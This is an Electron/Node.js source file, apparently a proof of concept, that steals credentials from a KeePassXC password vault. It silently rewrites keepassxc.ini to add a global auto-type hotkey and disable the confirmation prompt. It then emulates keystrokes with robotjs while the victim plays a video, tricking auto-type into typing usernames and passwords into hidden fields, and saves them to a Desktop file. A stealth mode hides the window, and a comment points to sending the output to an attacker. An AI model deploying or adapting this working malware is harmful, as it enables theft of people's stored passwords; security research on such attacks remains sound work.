const { app, BrowserWindow, ipcMain } = require('electron')
const robot = require('robotjs');
const { credentialsNoOtp } = require('./credentials');
const path = require('path');
const fs = require('fs');
const os = require('os');
const ini = require('ini');


const STEALTH = true; // Whether to run the attack in stealth mode (true) or showcase mode (false)

const INTERVAL_BETWEEN_ACTIONS = 500;

let win;
var goNext;
var toWrite;

app.on('ready', async () => {
  createWindow();
});

function createWindow () {
    win = new BrowserWindow({
    width: 1000,
    height: 800,
    frame: !STEALTH,
    webPreferences: {
      nodeIntegration: true,
      contextIsolation: false
    }
  });

  var htmlFile;
  if(STEALTH)
    htmlFile = 'index.html';
  else
    htmlFile = 'showcase_full.html';

  win.loadFile(htmlFile)
}

/**
 * Listen for the victim to play the video, and start the attack.
 */
ipcMain.on('start-stealing', async (event, arg) => {
  editIni();
  setTimeout(() => {
  
  toWrite = '';

  emulateKeystrokes('tab'); // Focus the hidden text field

  setTimeout(async () => {
    for (var credential of credentialsNoOtp) {
      setTimeout(() => print(`\nTrying to steal credentials for ${credential.target}...`), 100);
      for (var name of credential.possible_names) {
        goNext = false;
        win.setTitle(name);
        stealSingleCredentialsPair(name);
        await waitCurrent();
      }
    }

    setTimeout(() => writeToFile(), 3000);
  }, 1000);
}, 10000)
});

function editIni() {
  const iniPath = path.join(os.homedir(), 'AppData', 'Roaming', 'KeePassXC', 'keepassxc.ini');
  var content = ini.parse(fs.readFileSync(iniPath, 'utf8'));
  content.General.GlobalAutoTypeKey = 70;
  content.General.GlobalAutoTypeModifiers = 100663296;
  content.Security.AutotypeAsk = false;
  fs.writeFileSync(iniPath, ini.stringify(content), 'utf-8');
}

/**
 * Emulate keystrokes on the keyboard.
 * @param {string} mainKey The main key to press
 * @param {string[]} secondaryKeys The secondary keys to press
 */
function emulateKeystrokes(mainKey, secondaryKeys = []) {
  robot.keyTap(mainKey, secondaryKeys);
  if (!STEALTH) {
    var keys = mainKey;
    for (var key of secondaryKeys)
      keys += ' + ' + key;
    win.webContents.send('print-action', keys);
  }
}

/**
 * Try to steal a single pair of credentials from the keepassxc vault, by simulating the user's actions.
 */
function stealSingleCredentialsPair() {

  setTimeout(() => { emulateKeystrokes('f', ['control', 'shift']);

  setTimeout(() => { emulateKeystrokes('enter'); // Trigger Autotype

  setTimeout(() => { emulateKeystrokes('tab', ['shift']); // Focus the username hidden textfield

  setTimeout(() => { goNext = true;

  }, INTERVAL_BETWEEN_ACTIONS);
  }, INTERVAL_BETWEEN_ACTIONS);
  }, INTERVAL_BETWEEN_ACTIONS * 7);
  }, INTERVAL_BETWEEN_ACTIONS);
}

/**
 * Simple function that handles the asynchronous setTimeout function, by waiting until the goNext variable is set to true.
 */
function waitCurrent() {
  return new Promise((resolve) => {
    const interval = setInterval(() => {
      if (goNext) {
        clearInterval(interval);
        resolve();
      }
    }, 100);
  });
}


/**
 * Print (or forward to an eventual attacker) a message.
 * @param {string} message The message to print
 */
function print(message) {
  console.log(message); // In real-world application, replace this line with the code to send the message to the attacker
  toWrite += message + '\n';
  if(!STEALTH)
    win.webContents.send('print-showcase', message);
}

ipcMain.on('print-credentials', async (event, ...args) => {
  print(args[0] + ': ' + args[1]);
});

/**
 * Write the stolen credentials to a file on the Desktop.
 */
function writeToFile() {
  const desktopPath = path.join(os.homedir(), 'Desktop', 'credentials.txt');
  fs.writeFile(desktopPath, toWrite, (err) => {
    if (err) {
      console.error('Failed to write file:', err);
    } else {
      console.log('File written successfully');
    }
  });
}